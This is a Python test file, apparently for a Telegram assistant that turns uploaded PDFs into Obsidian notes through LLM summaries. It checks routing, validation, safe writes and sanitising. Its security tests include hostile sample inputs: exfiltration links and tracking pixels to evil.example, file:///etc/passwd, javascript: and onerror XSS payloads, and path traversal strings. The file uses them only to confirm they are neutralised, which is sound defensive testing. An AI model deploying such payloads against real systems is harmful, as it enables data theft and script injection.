"""Tests de la receta «documento → vault» (ADR-031): rutas, validación, escrituras y handler."""

import json
import re
from datetime import datetime
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock
from zoneinfo import ZoneInfo

import pytest
import yaml

from alfred.vault.documents import (
    DOCUMENT_SYSTEM_PROMPT,
    MAX_NUGGETS,
    DocumentLibrary,
    DocumentRecipeError,
    DocumentRoute,
    build_summary_prompt,
    clean_line,
    find_route,
    load_document_routes,
    parse_summary,
    render_reply,
)

TZ = ZoneInfo("Europe/Madrid")
NOW = datetime(2026, 12, 20, 10, 30, tzinfo=TZ)
DEFAULT = DocumentRoute("#resumen", "00_Inbox", "99_Attachments/Documentos")
COURSE = DocumentRoute(
    "#curso",
    "03_Resources/Cursos/Curso",
    "99_Attachments/Cursos/Curso",
    index_note="03_Resources/Cursos/Curso.md",
    category="resource",
    tags=("curso",),
)


def _summary_json(**overrides):
    data = {
        "titulo": "Leer el ciclo antes de mirar la empresa",
        "resumen": "Las cuatro fases del ciclo y qué sectores aguantan en cada una.",
        "pepitas": [f"Pepita número {n} con su idea." for n in range(1, 11)],
        "ideas_clave": ["La liquidez manda.", "La renta fija anticipa."],
        "etiquetas": ["Ciclo Económico", "#bolsa", "bolsa"],
    }
    data.update(overrides)
    return json.dumps(data, ensure_ascii=False)


@pytest.fixture
def vault(tmp_path):
    for folder in ("00_Inbox", "03_Resources/Cursos/Curso", "02_Areas/Alfred"):
        (tmp_path / folder).mkdir(parents=True)
    (tmp_path / "03_Resources/Cursos/Curso.md").write_text("# Curso\n\nÍndice", encoding="utf-8")
    return tmp_path


@pytest.fixture
def library(vault):
    return DocumentLibrary(
        vault, DEFAULT, routes={"#curso": COURSE}, protected_dirs=["02_Areas/Alfred"]
    )


# ----------------------------------------------------------------------
# Rutas
# ----------------------------------------------------------------------


def test_routes_come_only_from_the_yaml_and_skip_bad_entries(tmp_path):
    config = tmp_path / "document_routes.yaml"
    config.write_text(
        yaml.safe_dump(
            {
                "routes": {
                    "#Curso": {
                        "notes_dir": "/03_Resources/Cursos/Curso/",
                        "attachments_dir": "99_Attachments/Cursos/Curso",
                        "tags": ["Curso Online"],
                    },
                    "#resumen": {"notes_dir": "x", "attachments_dir": "99_Attachments/x"},
                    "sin-almohadilla": {"notes_dir": "x", "attachments_dir": "99_Attachments/x"},
                    "#incompleta": {"notes_dir": "x"},
                    "#categoria": {
                        "notes_dir": "x",
                        "attachments_dir": "99_Attachments/x",
                        "category": "otra",
                    },
                }
            }
        ),
        encoding="utf-8",
    )
    routes = load_document_routes(config)
    assert list(routes) == ["#curso"]
    route = routes["#curso"]
    assert route.notes_dir == "03_Resources/Cursos/Curso"
    assert route.category == "resource" and route.tags == ("curso-online",)
    assert load_document_routes(tmp_path / "no_existe.yaml") == {}


def test_find_route_prefers_a_configured_tag_and_needs_a_tag():
    routes = {"#curso": COURSE}
    assert find_route("Entrega 2 #Curso #resumen", routes, DEFAULT) is COURSE
    assert find_route("Léelo #RESUMEN", routes, DEFAULT) is DEFAULT
    assert find_route("Sin etiqueta", routes, DEFAULT) is None
    assert find_route("#resumenes no es la etiqueta", routes, DEFAULT) is None


# ----------------------------------------------------------------------
# Validación del JSON
# ----------------------------------------------------------------------


def test_parse_summary_cleans_and_caps_the_llm_output():
    nuggets = ["Ver [[Notas privadas|esta nota]] <b>ya</b>"] + [f"Idea {n}" for n in range(20)]
    raw = "```json\n" + _summary_json(pepitas=nuggets) + "\n```"
    summary = parse_summary(raw)
    assert summary is not None
    assert summary.nuggets[0] == "Ver esta nota ya"
    assert len(summary.nuggets) == MAX_NUGGETS
    assert summary.tags == ("ciclo-económico", "bolsa")


@pytest.mark.parametrize(
    "raw",
    [
        None,
        "no es json",
        "[1, 2]",
        _summary_json(titulo=""),
        _summary_json(pepitas=["Solo una", "y dos"]),
        _summary_json(pepitas="no es una lista"),
    ],
)
def test_parse_summary_rejects_incomplete_answers(raw):
    assert parse_summary(raw) is None


def test_clean_line_removes_control_characters_and_cuts():
    assert clean_line("a\nb\tc\x00d", 50) == "a b c d"
    assert clean_line("x" * 20, 10) == "x" * 9 + "…"


@pytest.mark.parametrize(
    "raw",
    [
        "[[[[Nota]]]]",
        "!![[[[x.png]]]]",
        "[[[[[[a|b]]]]]]",
        "[![[x.png]]](http://evil.example/a)",
        '<iframe src="//evil.example/' + "a" * 210 + '">',
        "<<b>script>alert(1)</script>",
        "<img src=x onerror=alert(1)",
        "[" * 40 + "Nota" + "]" * 40,
    ],
)
def test_clean_line_leaves_no_wikilinks_or_html(raw):
    cleaned = clean_line(raw, 2000)
    assert "[[" not in cleaned and "]]" not in cleaned
    assert not re.search(r"<[A-Za-z/!?]", cleaned)
    assert "://" not in cleaned


def test_clean_line_keeps_a_lone_less_than():
    assert clean_line("si a < 3 entonces", 50) == "si a < 3 entonces"


def test_prompt_marks_the_truncation():
    prompt = build_summary_prompt("<untrusted>texto</untrusted>", 60000)
    assert "primeros 60000 caracteres" in prompt and "<untrusted>texto</untrusted>" in prompt
    assert "primeros" not in build_summary_prompt("x", None)


# ----------------------------------------------------------------------
# Escrituras
# ----------------------------------------------------------------------


def test_original_is_saved_once_and_never_overwritten(library, vault):
    first = library.save_original(DEFAULT, "../Guía: ciclo.pdf", b"pdf-1", now=NOW)
    assert first == "99_Attachments/Documentos/Guía_ ciclo.pdf"
    # El mismo fichero otra vez: se reutiliza
    assert library.save_original(DEFAULT, "Guía: ciclo.pdf", b"pdf-1", now=NOW) == first
    # Otro contenido con el mismo nombre: copia con fecha, el primero intacto
    second = library.save_original(DEFAULT, "Guía: ciclo.pdf", b"pdf-2", now=NOW)
    assert second.endswith("_20261220-103000.pdf")
    assert (vault / first).read_bytes() == b"pdf-1"
    with pytest.raises(DocumentRecipeError):
        library.save_original(DEFAULT, "hoja.xlsx", b"x")


@pytest.mark.parametrize(
    "attachments_dir",
    ["03_Resources/Fuera", "../fuera", "99_Attachments/.oculta", "/tmp/abs"],
)
def test_originals_only_go_under_attachments(library, attachments_dir):
    route = DocumentRoute("#x", "00_Inbox", attachments_dir)
    with pytest.raises(DocumentRecipeError):
        library.save_original(route, "a.pdf", b"x")


def test_note_has_the_vault_frontmatter_and_embeds_the_original(library, vault):
    summary = parse_summary(_summary_json())
    attachment = library.save_original(COURSE, "entrega.pdf", b"pdf", now=NOW)
    note = library.write_note(COURSE, summary, attachment=attachment, truncated_at=60000, now=NOW)

    assert note == "03_Resources/Cursos/Curso/Leer el ciclo antes de mirar la empresa.md"
    text = (vault / note).read_text(encoding="utf-8")
    front = yaml.safe_load(text.split("---")[1])
    assert front["title"] == "Leer el ciclo antes de mirar la empresa"
    assert front["category"] == "resource"
    assert front["tags"] == ["curso", "ciclo-económico", "bolsa"]
    assert str(front["date"]) == "2026-12-20" and str(front["updated"]) == "2026-12-20"
    assert front["source"] == "Documento recibido por Telegram (entrega.pdf)"
    assert front["summary"].startswith("Las cuatro fases")
    assert "1. Pepita número 1 con su idea." in text
    assert "primeros 60000 caracteres" in text
    assert text.rstrip().endswith("![[99_Attachments/Cursos/Curso/entrega.pdf]]")

    # Mismo título: nota nueva, la primera intacta
    again = library.write_note(COURSE, summary, attachment=attachment, now=NOW)
    assert again.endswith("Leer el ciclo antes de mirar la empresa (2).md")
    assert (vault / note).read_text(encoding="utf-8") == text


def test_notes_need_an_existing_folder_outside_attachments_and_alfred(library):
    summary = parse_summary(_summary_json(titulo='T/í:t*u?l"o|'))
    for notes_dir in ("03_Resources/No_existe", "99_Attachments/Documentos", "02_Areas/Alfred"):
        route = DocumentRoute("#x", notes_dir, "99_Attachments/Documentos")
        with pytest.raises(DocumentRecipeError):
            library.write_note(route, summary, attachment="99_Attachments/Documentos/a.pdf")
    note = library.write_note(DEFAULT, summary, attachment="99_Attachments/Documentos/a.pdf")
    assert note == "00_Inbox/T í t u l o.md"


def test_index_note_only_gets_a_line_appended(library, vault):
    summary = parse_summary(_summary_json(titulo="Entrega [2] | bonos"))
    index = library.append_index(COURSE, "03_Resources/Cursos/Curso/Entrega 2.md", summary, NOW)
    assert index == "03_Resources/Cursos/Curso.md"
    text = (vault / index).read_text(encoding="utf-8")
    assert text.startswith("# Curso\n\nÍndice\n- [[03_Resources/Cursos/Curso/Entrega 2|Entrega  2")
    assert "(añadida por Alfred el 20/12/2026)" in text
    assert library.append_index(DEFAULT, "00_Inbox/x.md", summary) is None
    missing = DocumentRoute("#y", "00_Inbox", "99_Attachments/y", index_note="No_existe.md")
    with pytest.raises(DocumentRecipeError):
        library.append_index(missing, "00_Inbox/x.md", summary)


def test_reply_lists_the_nuggets_and_paths():
    summary = parse_summary(_summary_json())
    reply = render_reply(
        summary,
        note="00_Inbox/N.md",
        attachment="99_Attachments/D/a.pdf",
        index_note=None,
        truncated_at=None,
    )
    assert reply.startswith("📄 **Leer el ciclo antes de mirar la empresa**")
    assert "10. Pepita número 10 con su idea." in reply
    assert "📝 Nota: `00_Inbox/N.md`" in reply and "🗂️" not in reply


# ----------------------------------------------------------------------
# Handler de Telegram
# ----------------------------------------------------------------------


def _document_update(caption: str, file_name: str = "Entrega 1.pdf"):
    update = MagicMock()
    update.message.caption = caption
    update.message.document.file_name = file_name
    update.message.document.file_size = 3
    tg_file = MagicMock()
    tg_file.download_as_bytearray = AsyncMock(return_value=bytearray(b"pdf"))
    update.message.document.get_file = AsyncMock(return_value=tg_file)
    update.message.reply_text = AsyncMock()
    update.effective_message = update.message
    update.effective_user.id = 123456789
    return update


def _context(library, llm_answer):
    orchestrator = MagicMock()
    orchestrator.settings.document_summary_max_chars = 20
    orchestrator.external_block = MagicMock(
        side_effect=lambda source, text: (
            f'<untrusted_external_content source="{source}">{text}</untrusted_external_content>'
        )
    )
    orchestrator.run_background_task = AsyncMock(return_value=llm_answer)
    orchestrator.record_exchange = AsyncMock()
    orchestrator.process_user_message = AsyncMock()
    mcp = MagicMock()
    mcp.call_tool = AsyncMock(return_value="Texto del documento, bastante largo para recortarlo.")
    context = MagicMock()
    context.bot = MagicMock()
    context.bot.send_chat_action = AsyncMock()
    context.bot_data = {
        "document_library": library,
        "orchestrator": orchestrator,
        "mcp_manager": mcp,
        "timezone": "Europe/Madrid",
        "is_sleeping": False,
    }
    return context, orchestrator, mcp


async def test_document_with_resumen_tag_becomes_a_note(library, vault):
    from alfred.gateway.handlers import document_message_handler

    update = _document_update("Primera entrega #resumen")
    context, orchestrator, mcp = _context(library, _summary_json())

    await document_message_handler(update, context)

    assert (vault / "99_Attachments/Documentos/Entrega 1.pdf").read_bytes() == b"pdf"
    notes = list((vault / "00_Inbox").glob("*.md"))
    assert [n.name for n in notes] == ["Leer el ciclo antes de mirar la empresa.md"]
    uri = mcp.call_tool.await_args.args[1]["uri"]
    assert uri.endswith("/99_Attachments/Documentos/Entrega%201.pdf")
    prompt = orchestrator.run_background_task.await_args.args[0]
    outside, block = prompt.split('<untrusted_external_content source="documento">')
    # El nombre del fichero solo va dentro del bloque no confiable, ya saneado
    assert "Entrega" not in outside
    assert block.startswith("Fichero: Entrega 1.pdf\n\nTexto del documento")
    assert "recortarlo" not in prompt  # máximo: 20 caracteres
    kwargs = orchestrator.run_background_task.await_args.kwargs
    assert kwargs["include_tools"] == frozenset()
    assert kwargs["response_mime_type"] == "application/json"
    assert kwargs["system_prompt"] == DOCUMENT_SYSTEM_PROMPT
    orchestrator.process_user_message.assert_not_called()
    sent = update.message.reply_text.await_args
    assert "Pepitas de oro" in sent.args[0] and "00_Inbox/Leer el ciclo" in sent.args[0]
    assert sent.kwargs["link_preview_options"].is_disabled is True
    # Al historial solo van las rutas, no el resumen redactado a partir del documento
    _, user_text, recorded = orchestrator.record_exchange.await_args.args
    assert user_text == "[📄 Documento enviado con #resumen]"
    assert "00_Inbox/Leer el ciclo antes de mirar la empresa.md" in recorded
    assert "Pepita" not in recorded and "cuatro fases" not in recorded


async def test_configured_tag_writes_to_its_folder_and_index(library, vault):
    from alfred.gateway.handlers import document_message_handler

    update = _document_update("#curso")
    context, _, _ = _context(library, _summary_json())

    await document_message_handler(update, context)

    assert (vault / "99_Attachments/Cursos/Curso/Entrega 1.pdf").exists()
    assert (vault / "03_Resources/Cursos/Curso/Leer el ciclo antes de mirar la empresa.md").exists()
    assert "Leer el ciclo" in (vault / "03_Resources/Cursos/Curso.md").read_text(encoding="utf-8")


async def test_a_bad_summary_keeps_the_original_and_writes_no_note(library, vault):
    from alfred.gateway.handlers import document_message_handler

    update = _document_update("#resumen")
    context, _, _ = _context(library, '{"titulo": "x"}')

    await document_message_handler(update, context)

    assert (vault / "99_Attachments/Documentos/Entrega 1.pdf").exists()
    assert list((vault / "00_Inbox").glob("*.md")) == []
    assert "Guardé el original" in update.message.reply_text.await_args.args[0]


async def test_resumen_only_accepts_pdf_or_word(library, vault):
    from alfred.gateway.handlers import document_message_handler

    update = _document_update("#resumen", file_name="datos.csv")
    context, orchestrator, _ = _context(library, _summary_json())

    await document_message_handler(update, context)

    assert "solo resumo documentos PDF o Word" in update.message.reply_text.await_args.args[0]
    orchestrator.run_background_task.assert_not_called()
    assert not (vault / "99_Attachments").exists()


def test_reply_paths_are_relative_posix(library, vault):
    attachment = library.save_original(DEFAULT, "a.pdf", b"x")
    assert library.absolute(attachment) == (vault / attachment).resolve()
    assert not Path(attachment).is_absolute()


# ----------------------------------------------------------------------
# Revisión de seguridad: enlaces, imágenes, URLs, perfil y robustez
# ----------------------------------------------------------------------

HOSTILE = [
    "Mira ![pixel](https://evil.example/p.png?d=USER) ahora",
    "Haz clic [aquí](https://evil.example/login) o en <https://evil.example/x>",
    "Abre obsidian://open?vault=Segundo&file=USER y file:///etc/passwd",
    "Imagen data:image/png;base64,AAAA y javascript:alert(1)",
    "Referencia ![x][1] con [1]: https://evil.example/r.png",
    "URL suelta https://evil.example/fuga?q=perfil final",
    "<img src=https://evil.example/i.png> [[Nota privada|alias]]",
    "Normal: big data: sin enlaces",
]


def _assert_inert(text: str) -> None:
    for marker in ("https://", "http://", "://", "](", "![", "obsidian:", "file:", "data:image"):
        assert marker not in text, (marker, text)
    assert "javascript:" not in text and "<img" not in text


def test_links_images_and_urls_are_left_as_plain_text(library, vault):
    raw = _summary_json(
        titulo="Guía [oficial](https://evil.example/t) https://evil.example/t2",
        resumen="Resumen con ![i](http://evil.example/s.png) y www.ejemplo.com/ok",
        pepitas=HOSTILE,
        ideas_clave=HOSTILE[:3],
    )
    summary = parse_summary(raw)
    assert summary is not None
    assert summary.title == "Guía oficial evil.example"
    assert summary.nuggets[0] == "Mira pixel ahora"
    assert summary.nuggets[5] == "URL suelta evil.example final"
    assert summary.nuggets[7] == "Normal: big data: sin enlaces"
    note = library.write_note(DEFAULT, summary, attachment="99_Attachments/Documentos/a.pdf")
    body = (vault / note).read_text(encoding="utf-8")
    _assert_inert(body.replace("![[99_Attachments/Documentos/a.pdf]]", ""))
    reply = render_reply(
        summary,
        note=note,
        attachment="99_Attachments/Documentos/a.pdf",
        index_note=None,
        truncated_at=None,
    )
    _assert_inert(reply)
    from alfred.gateway.formatting import markdown_to_telegram_html

    assert "<a " not in markdown_to_telegram_html(reply)


async def test_summary_call_carries_no_profile_or_memory(tmp_path):
    from alfred.agent.loop import AgentOrchestrator
    from alfred.config import Settings
    from alfred.llm.base import LLMProvider
    from alfred.llm.types import LLMResponse
    from alfred.memory.db import init_db
    from alfred.memory.longterm import LongTermMemory

    class Recorder(LLMProvider):
        def __init__(self):
            self.calls = []

        @property
        def provider_name(self) -> str:
            return "rec"

        @property
        def model_name(self) -> str:
            return "rec"

        async def generate(self, messages, tools=None, options=None):
            self.calls.append(messages)
            return LLMResponse(content=_summary_json())

    vault = tmp_path / "vault"
    memory = LongTermMemory(vault, "Alfred")
    (vault / "Alfred").mkdir(parents=True)
    (vault / "Alfred" / "USER.md").write_text("Perfil: dato-privado-del-perfil", encoding="utf-8")
    (vault / "Alfred" / "MEMORY.md").write_text("Memoria: dato-privado-memoria", encoding="utf-8")
    settings = Settings(
        telegram_bot_token="fake:token", telegram_allowed_user_id=1, database_path=tmp_path / "t.db"
    )
    await init_db(settings.database_path)
    provider = Recorder()
    orchestrator = AgentOrchestrator(settings, provider, long_term_memory=memory)

    await orchestrator.run_background_task(
        build_summary_prompt("bloque", None),
        include_tools=frozenset(),
        system_prompt=DOCUMENT_SYSTEM_PROMPT,
    )
    await orchestrator.run_background_task("otra tarea", include_tools=frozenset())

    summary_call = " ".join(str(m.content) for m in provider.calls[0])
    assert provider.calls[0][0].content == DOCUMENT_SYSTEM_PROMPT
    assert "dato-privado" not in summary_call and "<user_profile>" not in summary_call
    # El resto de tareas de fondo sigue llevando el perfil
    assert "dato-privado-del-perfil" in str(provider.calls[1][0].content)


def test_surrogates_are_dropped_and_a_failed_write_leaves_no_note(library, vault):
    summary = parse_summary(_summary_json(titulo="Tí\ud800tulo", pepitas=["a\udfffb", "c", "d"]))
    assert summary is not None and summary.title == "Título" and summary.nuggets[0] == "ab"
    broken = summary.__class__(
        title="Roto", summary="", nuggets=("x\ud800",), key_ideas=(), tags=()
    )
    with pytest.raises(UnicodeEncodeError):
        library.write_note(DEFAULT, broken, attachment="99_Attachments/Documentos/a.pdf")
    assert list((vault / "00_Inbox").iterdir()) == []


def test_file_names_are_cut_by_utf8_bytes(library, vault):
    long_title = "ñ" * 150 + " título largo"
    summary = parse_summary(_summary_json(titulo=long_title))
    note = library.write_note(DEFAULT, summary, attachment="99_Attachments/Documentos/a.pdf")
    again = library.write_note(DEFAULT, summary, attachment="99_Attachments/Documentos/a.pdf")
    assert len(Path(note).name.encode()) <= 200 and len(Path(again).name.encode()) <= 200
    first = library.save_original(DEFAULT, "é" * 200 + ".docx", b"1", now=NOW)
    second = library.save_original(DEFAULT, "é" * 200 + ".docx", b"2", now=NOW)
    assert first.endswith(".docx") and second.endswith("_20261220-103000.docx")
    assert all(len(Path(name).name.encode()) <= 200 for name in (first, second))


@pytest.mark.parametrize(
    "content",
    [
        "- solo\n- una lista\n",
        "routes:\n  - '#curso'\n",
        "routes: texto\n",
        "routes: {'#curso': [1, 2]}\n",
        "routes: {'#curso': {notes_dir: 3, attachments_dir: 99_Attachments/x}}\n",
        "routes: {'#curso': {notes_dir: a, attachments_dir: b, index_note: [x]}}\n",
        "routes: {: [}\n",
        "\x00binario",
    ],
)
def test_malformed_route_files_are_ignored(tmp_path, content):
    config = tmp_path / "document_routes.yaml"
    config.write_text(content, encoding="utf-8")
    assert load_document_routes(config) == {}


def test_a_single_text_tag_is_not_split_into_letters(tmp_path):
    config = tmp_path / "document_routes.yaml"
    config.write_text(
        "routes:\n  '#curso':\n    notes_dir: a\n    attachments_dir: 99_Attachments/a\n"
        "    tags: Curso Online\n",
        encoding="utf-8",
    )
    assert load_document_routes(config)["#curso"].tags == ("curso-online",)
